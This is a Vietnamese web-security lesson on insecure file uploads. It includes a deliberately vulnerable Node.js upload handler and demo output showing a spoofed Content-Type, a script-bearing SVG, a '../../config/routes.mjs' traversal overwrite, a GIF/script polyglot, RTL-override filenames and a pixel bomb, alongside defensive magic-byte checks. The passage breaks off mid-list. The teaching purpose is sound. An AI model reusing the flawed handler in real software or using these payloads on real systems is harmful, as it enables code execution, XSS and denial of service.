<h3>1. Vì sao tính năng tải file lên là mỏ vàng của kẻ tấn công — học từ số 0 qua hình ảnh đời thường</h3>
<p>Hãy bắt đầu bằng một hình ảnh đời thường cực kỳ dễ nhớ: <strong>cổng kiểm tra hành lý ký gửi ở sân bay</strong>. Khi gửi một chiếc vali, bạn có thể buộc lên tay cầm một tờ thẻ giấy tự ghi: <em>"Quần áo mềm — nặng 5 kg"</em>. Nhân viên an ninh sân bay có bao giờ chỉ liếc qua tờ thẻ giấy đó, mỉm cười rồi quẳng thẳng vali vào khoang hành khách không? Không bao giờ! Họ luôn áp dụng 5 chốt kiểm độc lập:</p>
<ol>
  <li><strong>Soi X-quang phần ruột bên trong</strong> — tuyệt đối không tin tờ giấy ghi ngoài vỏ.</li>
  <li><strong>Đặt lên cân điện tử đo trọng lượng thật</strong> — không tin con số hành khách tự khai.</li>
  <li><strong>Dán mã vạch do hệ thống tự sinh</strong> — không bao giờ cho hành khách tự viết nhãn định tuyến kiểu <code>../../buong-lai</code>.</li>
  <li><strong>Khoá trong khoang hàng tách biệt</strong> — cách ly hoàn toàn khỏi buồng lái và khoang hành khách.</li>
  <li><strong>Mọi thiết bị bên trong đều phải tắt nguồn suốt chuyến bay</strong> — không thứ gì trong hành lý được phép tự chạy.</li>
</ol>
<p>Trên web, đuôi tên tệp (<code>.jpg</code>) và header HTTP <code>Content-Type</code> (<code>image/jpeg</code>) chỉ giống hệt tờ thẻ giấy tự viết kia — phía người dùng (client) gõ gì vào đó cũng được. Hệ thống tệp (filesystem) và thư mục gốc web (webroot) trên máy chủ là buồng lái, còn trình duyệt của người dùng khác chính là khoang hành khách. Tải file lên an toàn nghĩa là bạn cài đủ cả 5 chốt an ninh sân bay ấy vào mã nguồn và kiến trúc.</p>

<p><strong>Lập trình viên thường vô tình tạo lỗ hổng tải file ở đâu trong đồ án trường (SWP391), thực tập OJT và dự án thật?</strong></p>
<ul>
  <li><strong>Ảnh đại diện (avatar):</strong> chỉ kiểm tên tệp kết thúc bằng <code>.png</code> hoặc kiểu MIME (Multipurpose Internet Mail Extensions — nhãn mô tả định dạng dữ liệu trên mạng) bắt đầu bằng <code>image/</code> — quên mất rằng <code>image/svg+xml</code> thực chất là tệp XML chạy được JavaScript!</li>
  <li><strong>Nộp bài tập / CV / hoá đơn PDF:</strong> lưu tệp bằng đúng tên gốc người dùng gửi lên (<code>req.file.originalname</code>) ngay vào thư mục <code>public/uploads/</code> mà Express hoặc Nginx đang mở công khai.</li>
  <li><strong>Tải thẳng lên đám mây bằng Presigned URL (đường dẫn ký sẵn có thời hạn):</strong> ký nguyên <code>Content-Type</code> mà frontend gửi lên, hoặc tin vào <code>key</code> (khoá định danh đối tượng) mà client gửi lên tuyến <code>/complete</code> mà không kiểm tra xem khoá đó có thuộc về người đang gọi hay không.</li>
  <li><strong>"Nhập ảnh từ URL" (Import from URL):</strong> kết hợp SSRF (<a href="/courses/web-security/learn?lessonSlug=sec-6-1-ssrf">Bài 6.1</a>) với bước ghi tệp bỏ qua bộ kiểm duyệt — vô tình đi vòng qua toàn bộ lớp bảo vệ của tuyến upload chính!</li>
</ul>

<p><strong>Tình huống giả định "nếu… thì sao": Một bạn sinh viên hỏi: "Mình đã đặt <code>&lt;input type="file" accept=".png,.jpg" /&gt;</code> trong React và kiểm <code>file.size &lt; 2MB</code> bằng TypeScript trước khi gọi API rồi — thế đã đủ an toàn chưa?"</strong> Chưa hề! Kiểm tra ở frontend chỉ phục vụ <em>trải nghiệm người dùng (UX)</em> để người dùng thật đỡ phải chờ tải một tệp quá lớn rồi mới báo lỗi. Kẻ tấn công không hề bấm vào giao diện React của bạn — họ gửi thẳng yêu cầu HTTP bằng <code>curl</code>, chỉnh sửa yêu cầu trong DevTools/Burp Suite hoặc viết đoạn mã Node 5 dòng bắn thẳng vào API. Mọi chốt bảo mật thật sự BẮT BUỘC phải nằm ở phía máy chủ và tầng lưu trữ.</p>

<div class="lz-flow">
  <div class="lz-step"><span class="lz-k">Bước 1</span><span class="lz-t">Chỉ nhìn bề mặt</span><span class="lz-d">Backend chỉ kiểm đuôi <code>.jpg</code> hoặc header <code>Content-Type: image/*</code>, bỏ qua hoàn toàn các byte dữ liệu thật bên trong.</span></div>
  <div class="lz-step"><span class="lz-k">Bước 2</span><span class="lz-t">Thả lỏng tên tệp &amp; dung lượng</span><span class="lz-d">Backend ghép thẳng <code>req.file.originalname</code> vào <code>public/uploads/</code> và tin số liệu kích thước client tự khai thay vì đếm byte thực nhận theo stream.</span></div>
  <div class="lz-step"><span class="lz-k">Bước 3</span><span class="lz-t">Lọt vào vùng tin cậy</span><span class="lz-d">Tệp script đội lốt, tệp SVG hoặc tệp đi ngược thư mục rơi thẳng vào webroot hoặc cùng tên miền (origin) giữ cookie đăng nhập.</span></div>
  <div class="lz-step"><span class="lz-k">Bước 4</span><span class="lz-t">Thực thi mã hoặc sập hệ thống</span><span class="lz-d">Server chạy nhầm web shell (RCE), trình duyệt nạn nhân chạy HTML/SVG (Stored XSS), hoặc RAM/ổ đĩa bị bơm đầy gây sập (DoS).</span></div>
</div>

<p><img src="https://media.cuongthai.com/images/courses/web-security/sec-6-2-upload-a1.webp" alt="So sánh giữa cách kiểm tra tải file lỏng lẻo chỉ nhìn tên vỏ hay header MIME bên ngoài với máy quét X-quang kiểm tra magic bytes thật, tái mã hoá ảnh và lưu tệp đã xác thực vào kho lưu trữ đám mây cô lập."></p>
<p><em>Hình trên:</em> khác biệt cốt lõi giữa việc chỉ nhìn cái nhãn treo ngoài vỏ kiện hàng so với việc soi X-quang phần ruột thật (magic bytes), tái mã hoá ảnh sạch và cất tệp vào kho lưu trữ đám mây tách biệt hoàn toàn với máy chủ ứng dụng.</p>

<p>Dưới đây là 4 nhóm hậu quả lớn nhất do tải file không an toàn và ánh xạ sang <strong>OWASP Top 10:2025</strong> (kèm mã năm 2021 để bạn dễ đối chiếu khi đi phỏng vấn):</p>
<table>
  <thead>
    <tr>
      <th>Nhóm tấn công</th>
      <th>Kẻ xấu tải lên thứ gì</th>
      <th>Hậu quả thực tế</th>
      <th>OWASP Top 10:2025 (và 2021) / CWE</th>
    </tr>
  </thead>
  <tbody>
    <tr>
      <td><strong>Thực thi phía máy chủ (Web Shell / RCE trình phân tích)</strong></td>
      <td><code>.php</code>, <code>.jsp</code>, <code>.mjs</code> rơi vào webroot, hoặc ảnh chế bẫy ImageMagick/ExifTool</td>
      <td>Chiếm quyền thực thi mã từ xa (RCE) trên máy chủ backend</td>
      <td>A06:2025 Insecure Design (A04:2021) &amp; A02:2025 Misconfiguration (A05:2021) · CWE-434</td>
    </tr>
    <tr>
      <td><strong>Thực thi phía trình duyệt (Stored XSS)</strong></td>
      <td><code>.svg</code> (<code>image/svg+xml</code>), <code>.html</code>, <code>.js</code>, hoặc tệp polyglot trả về trên cùng origin ứng dụng</td>
      <td>Đánh cắp phiên/dữ liệu nạn nhân, xuyên thủng CSP trên cùng tên miền (<a href="/courses/web-security/learn?lessonSlug=sec-2-4-csp">Bài 2.4</a>)</td>
      <td>A05:2025 Injection (A03:2021) · CWE-79 &amp; CWE-434</td>
    </tr>
    <tr>
      <td><strong>Đi ngược thư mục / Chiếm khoá lưu trữ</strong></td>
      <td>Tên tệp <code>../../config/routes.mjs</code>, tệp nén Zip Slip, hoặc khoá R2 của người khác gửi lên <code>/complete</code></td>
      <td>Ghi đè tệp cấu hình/mã nguồn máy chủ hoặc xoá mất tệp của người dùng khác</td>
      <td>A01:2025 Broken Access Control (A01:2021) · CWE-22 &amp; CWE-639</td>
    </tr>
    <tr>
      <td><strong>Cạn kiệt tài nguyên (DoS / Độn chi phí)</strong></td>
      <td>Luồng <code>Transfer-Encoding: chunked</code> nhiều GB (không có <code>Content-Length</code>) hoặc số kích thước tự khai giả mạo, bom pixel PNG 50.000&times;50.000, tệp mồ côi trên R2</td>
      <td>Tràn RAM chết tiến trình, đầy ổ đĩa làm sập CSDL, hoặc tăng vọt hoá đơn lưu trữ đám mây</td>
      <td>A06:2025 Insecure Design (A04:2021) &amp; A10:2025 Exceptional Conditions · CWE-400 / CWE-409</td>
    </tr>
  </tbody>
</table>

<h3>2. Nhìn tận mắt 4 lỗ hổng tải file cổ điển vỡ ngay trên máy bạn</h3>
<p>Đừng bao giờ học thuộc lý thuyết suông — hãy chạy thật và nhìn một hàm xử lý tải file ngây thơ gục ngã ngay trước mắt. Chương trình dưới đây (<code>chay/sec-6-2-upload/01-upload-loi-va-khai-thac.mjs</code>) mô phỏng một backend đồ án sinh viên ghi tệp vào thư mục tạm <code>public/uploads/</code> (và tự dọn sạch thư mục tạm trong khối <code>finally</code> nên không để rác trên máy bạn). Nó mắc đúng 4 lỗi phổ biến nhất:</p>
<pre><code class="language-javascript"><span class="tok-comment">// chay/sec-6-2-upload/01-upload-loi-va-khai-thac.mjs (trích đoạn lõi — bản đầy đủ trong thư mục chay/)</span>
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';

const workDir = fs.mkdtempSync(path.join(os.tmpdir(), 'labflow-upload-vuln-'));
const uploadDir = path.join(workDir, 'public', 'uploads');
const configDir = path.join(workDir, 'config');
fs.mkdirSync(uploadDir, { recursive: true });
fs.mkdirSync(configDir, { recursive: true });
fs.writeFileSync(path.join(configDir, 'routes.mjs'), '// file cau hinh he thong&#92;nexport const adminEnabled = false;&#92;n');

function naiveUploadHandler({ originalName, declaredContentType, declaredLength, chunks }) {
  <span class="tok-comment">// LỖI 1: chỉ tin Content-Type do client gửi trong HTTP header</span>
  if (!declaredContentType.startsWith('image/')) {
    return { status: 400, error: 'Only image/* allowed' };
  }
  <span class="tok-comment">// LỖI 2: chỉ tin kích thước do client tự khai (vd field fileSize / header tự đặt), không đếm byte thực tế khi đọc stream</span>
  const MAX_BYTES = 1024 * 1024; <span class="tok-comment">// 1 MB</span>
  if (declaredLength &gt; MAX_BYTES) {
    return { status: 413, error: 'File too large' };
  }
  const body = Buffer.concat(chunks);
  <span class="tok-comment">// LỖI 3: ghép thẳng tên tệp của client vào thư mục public/uploads (dính Path Traversal!)</span>
  const destPath = path.join(uploadDir, originalName);
  fs.writeFileSync(destPath, body);
  <span class="tok-comment">// LỖI 4: phục vụ tệp bằng đúng Content-Type client khai ngay trên cùng tên miền web</span>
  return {
    status: 201,
    savedTo: path.relative(workDir, destPath),
    publicUrl: &#96;/uploads/&#36;{originalName}&#96;,
    servedContentType: declaredContentType,
    actualBytesWritten: body.length,
  };
}</code></pre>
<p>Chạy lệnh <code>node chay/sec-6-2-upload/01-upload-loi-va-khai-thac.mjs</code> trên terminal và đọc kỹ từng dòng kết quả thật:</p>
<div class="out">=== DEMO 1: 4 LO HONG UPLOAD CO DIEN (MO PHONG CUC BO) ===

[1] Gia mao Content-Type (HTML mang nhan image/png):
    Ket qua: {"status":201,"savedTo":"public/uploads/avatar.html","publicUrl":"/uploads/avatar.html","servedContentType":"image/png","actualBytesWritten":78}
    Ruot thuc te 16 byte dau: &lt;!DOCTYPE html&gt;&lt;

[2] SVG chua JavaScript (image/svg+xml lot qua check image/*):
    Ket qua: {"status":201,"savedTo":"public/uploads/lab-diagram.svg","publicUrl":"/uploads/lab-diagram.svg","servedContentType":"image/svg+xml","actualBytesWritten":78}
    Nguy hiem: trinh duyet mo /uploads/lab-diagram.svg se chay onload=alert(document.domain)!

[3] Path traversal qua ten file ../../config/routes.mjs:
    Ket qua: {"status":201,"savedTo":"config/routes.mjs","publicUrl":"/uploads/../../config/routes.mjs","servedContentType":"image/jpeg","actualBytesWritten":64}
    Noi dung config/routes.mjs sau khi bi ghi de:
    // BI GHI DE BOI KE TAN CONG! | export const adminEnabled = true;

[4] Tin kich thuoc client tu khai (khai 512 B, gui that 2.5 MB):
    Ket qua: {"status":201,"savedTo":"public/uploads/huge.jpg","publicUrl":"/uploads/huge.jpg","servedContentType":"image/jpeg","actualBytesWritten":2621440}
    Vuot han muc 1 MB gap: 2.5 lan!</div>

<p>Nhìn kỹ những gì vừa diễn ra — cả 4 đòn tấn công đều nhận về <code>201 Created</code>! Ở <strong>[1]</strong>, mã HTML/JS nguyên chất lọt qua trót lọt chỉ vì kẻ xấu gửi kèm <code>Content-Type: image/png</code>; lát sau khi Nginx hoặc middleware tĩnh của Express trả tệp <code>avatar.html</code> dựa theo đuôi <code>.html</code>, trình duyệt mở nó như một trang web thật ngay trên tên miền của bạn. Ở <strong>[2]</strong>, kẻ tấn công thậm chí chẳng cần nói dối: <code>image/svg+xml</code> vốn dĩ bắt đầu bằng <code>image/</code>! Ở <strong>[3]</strong>, lệnh <code>path.join(uploadDir, '../../config/routes.mjs')</code> bước thẳng ra ngoài <code>public/uploads/</code> và ghi đè luôn <code>config/routes.mjs</code> (đúng kiểu Path Traversal bạn đã học ở <a href="/courses/web-security/learn?lessonSlug=sec-1-3-lenh">Bài 1.3</a>). Và ở <strong>[4]</strong>, Demo 1 mô phỏng lỗi kinh điển là <strong>tin vào số kích thước do client tự khai</strong> (như trường <code>fileSize</code> trong form, header tự đặt kiểu <code>X-File-Size</code>, hay kích thước riêng của một phần trong multipart) thay vì đếm byte thật theo stream: client báo 512 byte nhưng 2,5 MB vẫn đổ vào RAM. <em>Lưu ý trên đường truyền HTTP thật:</em> Nginx và trình phân tích HTTP của Node sẽ cắt body đúng theo <code>Content-Length</code> (dữ liệu thừa bị từ chối hoặc coi là request kế tiếp), nên ngoài thực tế kẻ tấn công vượt chốt kích thước bằng cách gửi <code>Transfer-Encoding: chunked</code> (<em>không có</em> header <code>Content-Length</code>) hoặc làm giả số liệu kích thước tự khai mà handler đang tin.</p>

<div class="pitfall co-tieu-de"><p><strong>Bẫy — coi SVG (<code>image/svg+xml</code>) như một định dạng ảnh vô hại.</strong> Rất nhiều lập trình viên cho phép <code>image/*</code> ở chức năng tải ảnh đại diện, logo hay sơ đồ vì ảnh SVG phóng to không bị vỡ nét. Nhưng bên dưới lớp vỏ "ảnh vector", SVG thực chất là một <strong>tài liệu XML</strong> hỗ trợ đầy đủ thẻ <code>&lt;script&gt;</code> và sự kiện <code>onload="..."</code>. Nếu ứng dụng trả trực tiếp tệp SVG đó trên cùng tên miền (ví dụ <code>https://labflow.example/uploads/logo.svg</code>), bất kỳ ai mở link ấy sẽ kích hoạt JavaScript độc hại với trọn vẹn quyền truy cập phiên và API trên tên miền đó — tức Stored XSS tức thì (<a href="/courses/web-security/learn?lessonSlug=sec-2-1-cac-loai">Bài 2.1</a>)! Tuyệt đối không cho tải SVG thô làm ảnh đại diện; nếu sản phẩm thực sự cần người dùng đính kèm tệp SVG để chia sẻ cho nhau, hãy hạ <code>Content-Type</code> trả về xuống <code>application/octet-stream</code> kèm <code>Content-Disposition: attachment</code>, hoặc làm sạch ở server rồi phục vụ từ một tên miền cát (sandbox domain) tách biệt hoàn toàn.</p></div>

<h3>3. Kiểm kiểu file thật: Magic bytes, tệp đa dạng (Polyglot) và vì sao tái mã hoá ảnh là chốt cuối</h3>
<p>Nếu không thể tin đuôi tên tệp (<code>.png</code>) và cũng không thể tin header HTTP <code>Content-Type</code>, vậy máy tính dựa vào đâu để biết một tệp <em>thực sự</em> là định dạng gì? Câu trả lời là đọc <strong>Magic bytes (byte ma thuật — chữ ký nhị phân đầu tệp)</strong>: chuỗi byte cố định nằm ngay những vị trí đầu tiên theo đặc tả của hầu hết mọi định dạng nhị phân.</p>
<p>Hãy hình dung magic bytes như dấu vân tay DNA in thẳng vào vài byte đầu của tệp. Dù ai đó đổi tên <code>payload.html</code> thành <code>con-meo.png</code>, các byte đầu tiên của nó ở hệ thập lục phân (hex) vẫn là <code>3C 21 44 4F</code> (ký tự ASCII <code>&lt;!DO</code>), không bao giờ khớp chữ ký 8 byte chuẩn của ảnh PNG là <code>89 50 4E 47 0D 0A 1A 0A</code>:</p>
<table>
  <thead>
    <tr>
      <th>Định dạng</th>
      <th>Kiểu MIME</th>
      <th>Magic bytes (Hex)</th>
      <th>Gợi ý ASCII / Ghi chú vị trí (offset)</th>
    </tr>
  </thead>
  <tbody>
    <tr>
      <td><strong>PNG</strong></td>
      <td><code>image/png</code></td>
      <td><code>89 50 4E 47 0D 0A 1A 0A</code></td>
      <td><code>.PNG....</code> (từ byte 0; ngay sau đó là khối <code>IHDR</code> chứa chiều rộng/cao ở byte 16–23)</td>
    </tr>
    <tr>
      <td><strong>JPEG</strong></td>
      <td><code>image/jpeg</code></td>
      <td><code>FF D8 FF</code></td>
      <td>Dấu bắt đầu ảnh <code>FF D8</code> + dấu phân đoạn <code>FF</code> (vd <code>E0</code> JFIF hoặc <code>E1</code> EXIF)</td>
    </tr>
    <tr>
      <td><strong>WebP</strong></td>
      <td><code>image/webp</code></td>
      <td><code>52 49 46 46 ?? ?? ?? ?? 57 45 42 50</code></td>
      <td>Chữ <code>RIFF</code> ở byte 0–3 + 4 byte kích thước + chữ <code>WEBP</code> ở byte 8–11</td>
    </tr>
    <tr>
      <td><strong>GIF</strong></td>
      <td><code>image/gif</code></td>
      <td><code>47 49 46 38 39 61</code> (hoặc <code>37 61</code>)</td>
      <td>Chuỗi <code>GIF89a</code> hoặc <code>GIF87a</code> từ byte 0</td>
    </tr>
    <tr>
      <td><strong>PDF</strong></td>
      <td><code>application/pdf</code></td>
      <td><code>25 50 44 46 2D</code></td>
      <td>Chuỗi <code>%PDF-</code> từ byte 0</td>
    </tr>
    <tr>
      <td><strong>ZIP / DOCX / XLSX / JAR</strong></td>
      <td><code>application/zip</code></td>
      <td><code>50 4B 03 04</code></td>
      <td><code>PK..</code> — lưu ý các tệp Office (<code>.docx</code>, <code>.xlsx</code>) và <code>.jar</code> của Java bên trong đều là tệp nén ZIP!</td>
    </tr>
  </tbody>
</table>

<p><strong>Hình dung 24 byte đầu tiên của một tệp ảnh PNG:</strong> trước khi đọc mã Demo 2, hãy nhìn cách tệp PNG xếp chữ ký và kích thước ảnh nối tiếp nhau trong đúng 24 byte đầu (đánh số từ <code>0</code> đến <code>23</code>):</p>
<div class="lz-flow">
  <div class="lz-step"><span class="lz-k">Byte 0–7 (8 B)</span><span class="lz-t">Chữ ký PNG</span><span class="lz-d"><code>89 50 4E 47 0D 0A 1A 0A</code> — dấu vân tay nhị phân cố định xác nhận phần đầu giống PNG.</span></div>
  <div class="lz-step"><span class="lz-k">Byte 8–11 (4 B)</span><span class="lz-t">Độ dài chunk</span><span class="lz-d"><code>00 00 00 0D</code> (= 13 byte) — độ dài phần dữ liệu của khối <code>IHDR</code> nằm ngay phía sau.</span></div>
  <div class="lz-step"><span class="lz-k">Byte 12–15 (4 B)</span><span class="lz-t">Tên khối "IHDR"</span><span class="lz-d"><code>49 48 44 52</code> — 4 ký tự ASCII <code>"IHDR"</code> (Image Header), đọc bằng <code>buf.subarray(12, 16)</code>.</span></div>
  <div class="lz-step"><span class="lz-k">Byte 16–19 (4 B)</span><span class="lz-t">Width (4 byte)</span><span class="lz-d">Chiều rộng ảnh 32-bit (vd <code>00 00 02 00</code> = <code>512</code> px), đọc bằng <code>buf.readUInt32BE(16)</code>.</span></div>
  <div class="lz-step"><span class="lz-k">Byte 20–23 (4 B)</span><span class="lz-t">Height (4 byte)</span><span class="lz-d">Chiều cao ảnh 32-bit (vd <code>00 00 02 00</code> = <code>512</code> px), đọc bằng <code>buf.readUInt32BE(20)</code>.</span></div>
</div>
<p><strong>Cách đọc 5 ô trên trong Node.js (giải thích nhanh cú pháp):</strong> dữ liệu nhị phân nằm trong <code>Buffer</code> — cứ hình dung như một mảng các ô byte, mỗi ô chứa một số từ <code>0</code> đến <code>255</code> (viết ở hệ thập lục phân hex 2 chữ số như <code>0x89</code> để mọi byte thẳng hàng gọn gàng). Trong Demo 2 dưới đây, <code>buf.subarray(12, 16)</code> cắt ra lát nhìn của ô thứ 3 (byte <code>12–15</code>, không sao chép bộ nhớ) rồi đổi sang chuỗi <code>'IHDR'</code>. Tiếp theo, <code>buf.readUInt32BE(16)</code> và <code>buf.readUInt32BE(20)</code> đọc ô thứ 4 và ô thứ 5 (byte <code>16–19</code> và <code>20–23</code>) thành hai số nguyên không dấu 32-bit theo thứ tự <strong>Big-Endian</strong> (byte hàng cao đứng trước, giống hệt cách người đọc số từ trái sang phải: <code>00 00 02 00</code> = <code>0x0200</code> = <code>512</code> pixel).</p>

<p>Giờ hãy chạy Demo 2 (<code>chay/sec-6-2-upload/02-magic-bytes-va-polyglot.mjs</code>) để soi 5 tệp nhị phân thật — gồm PNG giả mạo, <strong>tệp đa dạng (Polyglot) GIF/HTML</strong>, và một <strong>bom điểm ảnh PNG (Pixel Flood)</strong> chỉ nặng đúng 33 byte:</p>
<pre><code class="language-javascript"><span class="tok-comment">// chay/sec-6-2-upload/02-magic-bytes-va-polyglot.mjs (hàm soi magic bytes lõi)</span>
function inspectMagicBytes(buf) {
  if (buf.length &gt;= 24 &amp;&amp;
      buf[0] === 0x89 &amp;&amp; buf[1] === 0x50 &amp;&amp; buf[2] === 0x4e &amp;&amp; buf[3] === 0x47 &amp;&amp;
      buf[4] === 0x0d &amp;&amp; buf[5] === 0x0a &amp;&amp; buf[6] === 0x1a &amp;&amp; buf[7] === 0x0a &amp;&amp;
      buf.subarray(12, 16).toString('ascii') === 'IHDR') {
    const width = buf.readUInt32BE(16);
    const height = buf.readUInt32BE(20);
    return { kind: 'PNG', mime: 'image/png', width, height };
  }
  if (buf.length &gt;= 3 &amp;&amp; buf[0] === 0xff &amp;&amp; buf[1] === 0xd8 &amp;&amp; buf[2] === 0xff) {
    return { kind: 'JPEG', mime: 'image/jpeg' };
  }
  if (buf.length &gt;= 12 &amp;&amp;
      buf.subarray(0, 4).toString('ascii') === 'RIFF' &amp;&amp;
      buf.subarray(8, 12).toString('ascii') === 'WEBP') {
    return { kind: 'WEBP', mime: 'image/webp' };
  }
  if (buf.length &gt;= 5 &amp;&amp; buf.subarray(0, 5).toString('ascii') === '%PDF-') {
    return { kind: 'PDF', mime: 'application/pdf' };
  }
  if (buf.length &gt;= 6 &amp;&amp; (buf.subarray(0, 6).toString('ascii') === 'GIF89a' || buf.subarray(0, 6).toString('ascii') === 'GIF87a')) {
    return { kind: 'GIF', mime: 'image/gif' };
  }
  return { kind: 'UNKNOWN', mime: 'application/octet-stream' };
}</code></pre>
<p>Kết quả chạy thật lệnh <code>node chay/sec-6-2-upload/02-magic-bytes-va-polyglot.mjs</code>:</p>
<div class="out">=== DEMO 2: KIEM TRA MAGIC BYTES, POLYGLOT VA PIXEL FLOOD ===

Tep: avatar-that.png (client khai: image/png, kich thuoc: 33 B)
  12 byte dau (hex): 89 50 4e 47 0d 0a 1a 0a 00 00 00 0d
  Nhan dien that   : PNG (image/png)
  Quyet dinh       : HOP LE — anh 512x512 (~1.0 MB RAM khi giai nen).

Tep: bao-cao.pdf (client khai: application/pdf, kich thuoc: 29 B)
  12 byte dau (hex): 25 50 44 46 2d 31 2e 37 0a 31 20 30
  Nhan dien that   : PDF (application/pdf)
  Quyet dinh       : HOP LE — khop magic bytes; khi tra ve phai kem nosniff + Content-Disposition: attachment.

Tep: gia-mao.png (client khai: image/png, kich thuoc: 40 B)
  12 byte dau (hex): 3c 21 44 4f 43 54 59 50 45 20 68 74
  Nhan dien that   : UNKNOWN (application/octet-stream)
  Quyet dinh       : CHAN — chu ky nhi phan KHONG khop bat ky dinh dang cho phep nao!

Tep: polyglot.gif (client khai: image/gif, kich thuoc: 39 B)
  12 byte dau (hex): 47 49 46 38 39 61 2f 2a 3c 73 63 72
  Nhan dien that   : GIF (image/gif)
  Canh bao Polyglot: 6 byte dau dung la GIF89a, nhung phan than lai giau chuoi &lt;script&gt;!
  Bai hoc          : Chi kiem magic bytes CHUA DU — phai tai ma hoa anh (re-encode) + nosniff + ten mien rieng!

Tep: pixel-bomb.png (client khai: image/png, kich thuoc: 33 B)
  12 byte dau (hex): 89 50 4e 47 0d 0a 1a 0a 00 00 00 0d
  Nhan dien that   : PNG (image/png)
  Quyet dinh       : CHAN PIXEL FLOOD — anh 50000x50000 = 2,500,000,000 px (~9536.7 MB RAM khi giai nen)!</div>

<p>Hãy dừng lại 10 giây để thấm hai bài học cực kỳ giá trị từ output trên:</p>
<ol>
  <li><strong>Tệp Polyglot (tệp hợp lệ cùng lúc hai định dạng) vượt qua được bước chỉ kiểm magic bytes!</strong> Nhìn vào <code>polyglot.gif</code>: 6 byte đầu thực sự đúng là <code>GIF89a</code> (<code>47 49 46 38 39 61</code>), nhưng ngay sau 6 byte đó lại giấu trọn vẹn mã HTML/JS! Tương tự, kẻ tấn công có thể nhét mã PHP hoặc JavaScript vào phần ghi chú EXIF của ảnh JPEG thật. Nếu bạn trả nguyên các byte gốc ra mà thiếu <code>nosniff</code> hoặc chạy trên máy chủ cấu hình lỏng, mã giấu bên trong vẫn có thể được thực thi.</li>
  <li><strong>Tái mã hoá ảnh (image re-encoding / transcoding) là chốt dọn sạch tối thượng cho ảnh.</strong> Với ảnh đại diện và ảnh bài viết, sau khi kiểm magic bytes và giới hạn số điểm ảnh, hãy đẩy ảnh qua một thư viện uy tín như <strong>Sharp</strong> (nền libvips) trên Node.js (xem khoá <a href="/courses/media-processing">Media Processing (Sharp + FFmpeg)</a>): giải mã ra điểm ảnh thô rồi mã hoá lại thành một tệp WebP/JPEG/PNG hoàn toàn mới. Chỉ một bước đó đạt liền 3 mục tiêu: (a) phá huỷ sạch mọi mã polyglot giấu ở đuôi tệp hoặc trường EXIF, (b) xoá siêu dữ liệu EXIF chứa toạ độ GPS nhà riêng / thông tin điện thoại của người dùng (bảo vệ quyền riêng tư!), và (c) đảm bảo tệp xuất ra đúng cấu trúc ảnh chuẩn 100%.</li>
</ol>

<p><strong>Đừng quên các mánh khoé đánh lừa bằng tên tệp:</strong></p>
<ul>
  <li><strong>Đuôi kép (Double extension):</strong> <code>shell.php.jpg</code> hoặc <code>baocao.pdf.html</code> — cấu hình Apache cũ hoặc regex ngây thơ chỉ kiểm có chữ <code>.jpg</code> ở đâu đó trong chuỗi sẽ dễ dàng bị đánh lừa.</li>
  <li><strong>Ký tự đảo chiều Unicode RTL Override (<code>U+202E</code>):</strong> một tên tệp chứa ký tự điều khiển đảo phải-sang-trái vô hình khiến <code>hoadon_&#92;u202Egpj.exe</code> hiển thị trên màn hình thành <code>hoadon_exe.jpg</code>, lừa nhân viên hỗ trợ bấm chạy tệp <code>.exe</code>!</li>
  <li><strong>Thuốc đặc trị triệt để cho MỌI trò đánh lừa tên tệp:</strong> tuyệt đối không dùng tên tệp do người dùng đặt để lưu trên đĩa hay làm khoá trên R2/S3! Hãy để máy chủ tự sinh một mã <strong>UUID</strong> ngẫu nhiên (ví dụ <code>uploads/{userId}/{uuid}.{safeExt}</code>), còn tên tệp gốc đã làm sạch chỉ lưu làm nhãn hiển thị trong PostgreSQL và được lọc sạch ký tự nguy hiểm trước khi đặt vào header <code>Content-Disposition</code>.</li>
</ul>

<div class="pitfall co-tieu-de"><p><strong>Bẫy — tin rằng chỉ cài <code>file-type</code> kiểm tra magic bytes là tệp tải lên đã an toàn tuyệt đối.</strong> Magic bytes chỉ chứng minh <em>vài byte đầu tiên</em> trông giống định dạng đó. Nó KHÔNG chặn được tệp polyglot <code>GIF89a&lt;script&gt;...</code>, KHÔNG chặn được tệp PDF thật có nhúng JavaScript/link lừa đảo, KHÔNG chặn được ảnh PNG 33 byte khai kích thước 50.000&times;50.000 pixel, và KHÔNG chặn được tệp <code>.docx</code> thật chứa macro độc hại. Magic bytes mới là Lớp 1 — bạn vẫn cần giới hạn pixel/dung lượng, tái mã hoá ảnh, lưu trữ R2/S3 cô lập và bộ header tải về an toàn.</p></div>

<h3>4. Kích thước file và bom giải nén: chặn cạn RAM và đầy ổ đĩa ở mọi tầng</h3>
<p>Ở Demo 1, chúng ta đã mô phỏng lỗi <strong>tin vào số kích thước do client tự khai</strong> (512 byte) trong khi thực tế 2,5 MB dữ liệu đổ vào. Trên đường truyền HTTP <em>thật</em>, đòn tấn công này xảy ra như thế nào? Cần phân biệt rõ: với kết nối HTTP thật, Nginx và trình phân tích HTTP của Node sẽ cắt body đúng theo số byte trong <code>Content-Length</code> (dữ liệu gửi thừa bị từ chối hoặc coi là request kế tiếp — nên kịch bản khai <code>Content-Length: 512</code> mà đẩy 2,5 MB trong cùng body không xảy ra trên parser HTTP chuẩn). Thay vào đó, tấn công thật vượt chốt kích thước theo hai cách: (1) dùng <code>Transfer-Encoding: chunked</code> (gửi theo từng mảnh, <em>không có</em> header <code>Content-Length</code> luôn!), khiến câu kiểm tra <code>if (req.headers['content-length'] &gt; MAX)</code> nhận <code>undefined</code> rồi cho qua tuốt; hoặc (2) khai gian một <strong>số liệu kích thước tự khai</strong> mà handler tin tưởng (field <code>fileSize</code> trong form, header tự đặt như <code>X-File-Size</code>, hay kích thước riêng của từng phần trong multipart). Nếu hàm Node.js gom hết mọi mảnh dữ liệu vào mảng trong RAM đợi tới sự kiện <code>end</code> rồi mới kiểm <code>buffer.length</code>, kẻ xấu chỉ cần bơm vài gigabyte là tiến trình Node.js chết ngay với lỗi <code>FATAL ERROR: JavaScript heap out of memory</code> trước khi dòng kiểm tra kích thước kịp chạy.</p>
<p>Quy tắc bất di bất dịch: <strong>phải đếm số byte thực nhận ngay khi từng mảnh (chunk) vừa tới, và lập tức huỷ/ngắt luồng (<code>req.destroy()</code>) ngay mili-giây <code>receivedBytes &gt; maxBytes</code></strong>.</p>
<p>Nguy hiểm hơn nữa là nhóm <strong>bom giải nén (decompression bombs)</strong> (bạn sẽ đào sâu thêm mảng chống DoS tổng thể ở <a href="/courses/web-security/learn?lessonSlug=sec-6-4-redos">Bài 6.4</a>):</p>
<ul>
